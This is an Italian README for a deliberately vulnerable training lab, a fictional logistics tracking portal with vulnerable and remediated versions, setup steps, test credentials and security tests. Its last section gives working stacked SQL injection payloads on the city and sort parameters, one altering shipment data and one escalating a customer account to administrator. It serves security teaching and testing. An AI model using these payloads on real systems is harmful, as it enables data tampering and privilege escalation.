# Modulo 01 - NordCargo Tracking Portal (ambiente di staging)

## Contesto

**NordCargo Logistics S.p.A.** e' un operatore di trasporto e logistica che gestisce spedizioni nazionali per clienti business. Il **Tracking Portal** permette al personale interno (operatori e amministratori) e ai clienti corporate di consultare lo stato delle spedizioni e il relativo storico eventi.

L'applicazione descritta qui e' la release **1.4.2-staging**, pubblicata in un ambiente di test in vista del rilascio in produzione. Il rilascio e' subordinato all'esito di un **penetration test** dell'applicazione.

L'ambiente di staging e' popolato con dati fittizi e puo' essere ripristinato in qualsiasi momento riavviando l'applicazione.

## Funzionalita' esposte

- **Autenticazione** con username e password e sessione web.
- **Profili utente**
  - `CUSTOMER`: vede esclusivamente le spedizioni della propria azienda.
  - `OPERATOR`: vede le spedizioni di tutti i clienti, comprese le note interne.
  - `ADMIN`: come l'operatore, piu' accesso al registro delle attivita' del portale.
- **Dashboard** con il riepilogo del numero di spedizioni per stato.
- **Ricerca spedizioni** con filtri per testo libero (codice o cliente), citta' (origine o destinazione) e stato, ordinamento per vari criteri e paginazione.
- **Dettaglio spedizione** con anagrafica, servizio, peso, consegna prevista e storico degli eventi.
- **Registro attivita'** (solo amministratori): accessi e ricerche effettuate sul portale.

### API REST

Il frontend web comunica con il backend tramite le seguenti API JSON (sessione tramite cookie).

| Metodo | Percorso | Descrizione |
|---|---|---|
| `POST` | `/api/auth/login` | Login (`username`, `password`) |
| `GET` | `/api/auth/me` | Utente corrente |
| `POST` | `/api/auth/logout` | Logout |
| `GET` | `/api/stats` | Spedizioni per stato |
| `GET` | `/api/shipments` | Ricerca. Parametri: `q`, `city`, `status`, `sort`, `dir`, `page`, `size` |
| `GET` | `/api/shipments/{id}` | Dettaglio spedizione |
| `GET` | `/api/shipments/{id}/events` | Storico eventi |
| `GET` | `/api/admin/audit` | Registro attivita' (solo `ADMIN`) |

## Architettura

| Componente | Tecnologia |
|---|---|
| Backend | Java 17+, Spring Boot 3.5, Spring MVC, JDBC |
| Database | H2 (in memoria, ricreato a ogni avvio) |
| Frontend | HTML / JavaScript statico servito dal backend |
| Build | Maven (Maven Wrapper incluso) |

Non e' necessario installare un database ne' altri servizi.

## Avvio

### Requisiti

- **JDK 17 o superiore** (testato con JDK 25).
- Connessione internet al primo avvio, per scaricare le dipendenze Maven.

### Configurazione JDK su Windows (PowerShell)

Se il terminale usa una JRE o una versione Java errata, imposta esplicitamente la JDK prima di avviare Maven.

```powershell
$env:JAVA_HOME="C:\Program Files\Java\jdk-25"
$env:Path="$env:JAVA_HOME\bin;$env:Path"

java -version
javac -version
```

Per renderla permanente su Windows:

1. Imposta `JAVA_HOME` a `C:\Program Files\Java\jdk-25` (o altra JDK 17+).
2. Metti `%JAVA_HOME%\bin` in cima alla variabile `Path`.
3. Riapri terminale e IDE.

### Da IDE (consigliato)

1. Aprire la cartella `vulnerable/` (oppure `remediation/`) come progetto Maven in IntelliJ IDEA, Eclipse/STS o VS Code (con Extension Pack for Java).
2. Attendere l'importazione delle dipendenze.
3. Eseguire la classe `it.nordcargo.tracking.TrackingApplication`.

### Da riga di comando

```bash
# Linux / macOS
./mvnw spring-boot:run

# Windows
.\mvnw.cmd spring-boot:run
```

### Istanze e porte

Le due cartelle sono progetti indipendenti e possono essere avviate contemporaneamente all'interno del modulo.

| Cartella | URL |
|---|---|
| `vulnerable/` | http://localhost:8010 |
| `remediation/` | http://localhost:8011 |

Nota operativa: la coppia `8010/8011` e' condivisa tra tutti i moduli del laboratorio. Tieni attivo un solo modulo per volta.

### Ripristino dello stato iniziale

Fermare e riavviare l'applicazione: schema e dati di esempio vengono ricreati a ogni avvio.

## Credenziali di test

| Username | Password | Profilo | Azienda |
|---|---|---|---|
| `acme.logistica` | `Customer!2024` | `CUSTOMER` | Acme Logistica S.r.l. |
| `techno.sud` | `Customer!2024` | `CUSTOMER` | Techno Sud S.p.A. |
| `l.bianchi` | `Operator!2024` | `OPERATOR` | - |
| `admin` | `Admin!Staging24` | `ADMIN` | - |

## Ambito del test

- Applicazione web e API REST sulle porte indicate, in esecuzione in locale.
- Obiettivo: valutare la sicurezza dell'applicazione rispetto ai profili utente descritti (riservatezza, integrita' e disponibilita' dei dati).
- Non sono in ambito attivita' verso sistemi diversi da quelli avviati localmente a partire da questo progetto.

## Vulnerabilita' in breve

Questo modulo mostra una vulnerabilita' di tipo **Stacked / Piggy-backed SQL Query**: in condizioni insicure, un input controllato dall'utente puo' far eseguire al database piu' statement SQL in una sola richiesta applicativa.

In pratica:

- l'input arriva dai filtri di ricerca (`q`, `city`, `sort`);
- il backend usa quei valori per costruire la query;
- una richiesta malevola puo' alterare l'operazione prevista.

La versione `remediation/` elimina questa esposizione mantenendo le stesse funzionalita' applicative.

## Navigazione e test da browser (senza proxy)

La ricerca legge i parametri direttamente dalla query string dell'URL. Dopo il login puoi testare da barra indirizzi, ad esempio:

- `http://localhost:8010/?q=NC24`
- `http://localhost:8010/?city=milano`
- `http://localhost:8010/?sort=eta&dir=asc&page=0&size=5`

La pagina aggiorna automaticamente l'URL quando cambi filtri o paginazione. Gli stessi percorsi possono essere provati su `http://localhost:8011` per confrontare vulnerable e remediation.

Esempi di percorsi da osservare nel lab:

- `/?q=<valore>`
- `/?city=<valore>`
- `/?sort=<valore>&dir=<valore>`

## Test automatici

I test sono in:

- `tests/vulnerable/`
- `tests/remediation/`

Ogni sottocartella e' un progetto Maven autonomo con la stessa suite black-box via HTTP.

Esecuzione:

```powershell
cd tests\vulnerable
.\mvnw.cmd test

cd ..\remediation
.\mvnw.cmd test
```

Per usare una URL diversa:

```powershell
.\mvnw.cmd test -Dbase.url=http://localhost:8010
```

## Tracciabilita' test -> codice

| Test | Codice coinvolto |
|---|---|
| [`cityParameterMustNotAlterShipmentData`](tests/vulnerable/src/test/java/it/nordcargo/tests/StackedQueriesSecurityTest.java#L57) | [ShipmentController.java#L41](vulnerable/src/main/java/it/nordcargo/tracking/web/ShipmentController.java#L41) · [ShipmentRepository.java#L55](vulnerable/src/main/java/it/nordcargo/tracking/repository/ShipmentRepository.java#L55) · [esecuzione #L64](vulnerable/src/main/java/it/nordcargo/tracking/repository/ShipmentRepository.java#L64) |
| [`sortParameterMustNotEscalatePrivileges`](tests/vulnerable/src/test/java/it/nordcargo/tests/StackedQueriesSecurityTest.java#L71) | [ShipmentController.java#L43](vulnerable/src/main/java/it/nordcargo/tracking/web/ShipmentController.java#L43) · [ShipmentRepository.java#L58](vulnerable/src/main/java/it/nordcargo/tracking/repository/ShipmentRepository.java#L58) · [esecuzione #L64](vulnerable/src/main/java/it/nordcargo/tracking/repository/ShipmentRepository.java#L64) |
| [`qParameterMustNotBreakEventsEndpoint`](tests/vulnerable/src/test/java/it/nordcargo/tests/StackedQueriesSecurityTest.java#L86) | [ShipmentController.java#L38](vulnerable/src/main/java/it/nordcargo/tracking/web/ShipmentController.java#L38) · [ShipmentRepository.java#L51](vulnerable/src/main/java/it/nordcargo/tracking/repository/ShipmentRepository.java#L51) · [esecuzione #L64](vulnerable/src/main/java/it/nordcargo/tracking/repository/ShipmentRepository.java#L64) |

## Payload di exploit per verificare la vulnerabilita'

Dopo il login come `acme.logistica` / `Customer!2024`, usa il seguente payload sul parametro `city`:

- Payload grezzo:
  `x%'); UPDATE shipments SET internal_notes='STACKED-city' WHERE id=1; --`

- URL da inviare:
  `http://localhost:8010/api/shipments?city=x%25%27%29%3B%20UPDATE%20shipments%20SET%20internal_notes%3D%27STACKED-city%27%20WHERE%20id%3D1%3B%20--`

Questo payload viene concatenato direttamente nella query SQL del backend. In una versione vulnerabile, la richiesta esegue una seconda istruzione SQL di aggiornamento insieme alla `SELECT` principale, modificando il campo `internal_notes` della spedizione con `id=1`.

Se vuoi verificare anche l'effetto di exploit sul parametro `sort`, puoi usare:

- Payload grezzo:
  `created_at; UPDATE app_users SET role='ADMIN' WHERE username='acme.logistica'; --`

- URL da inviare:
  `http://localhost:8010/api/shipments?sort=created_at%3B%20UPDATE%20app_users%20SET%20role%3D%27ADMIN%27%20WHERE%20username%3D%27acme.logistica%27%3B%20--`

Il meccanismo e' identico: il valore passato dall'utente viene inserito direttamente nel testo SQL e il database esegue l'istruzione aggiuntiva nello stesso round trip.

### Se la porta e' gia' occupata

Se un vecchio processo Java resta in ascolto su `8010` o `8011`, esegui dalla root del repository:

```powershell
.\scripts\free-ports.ps1
```

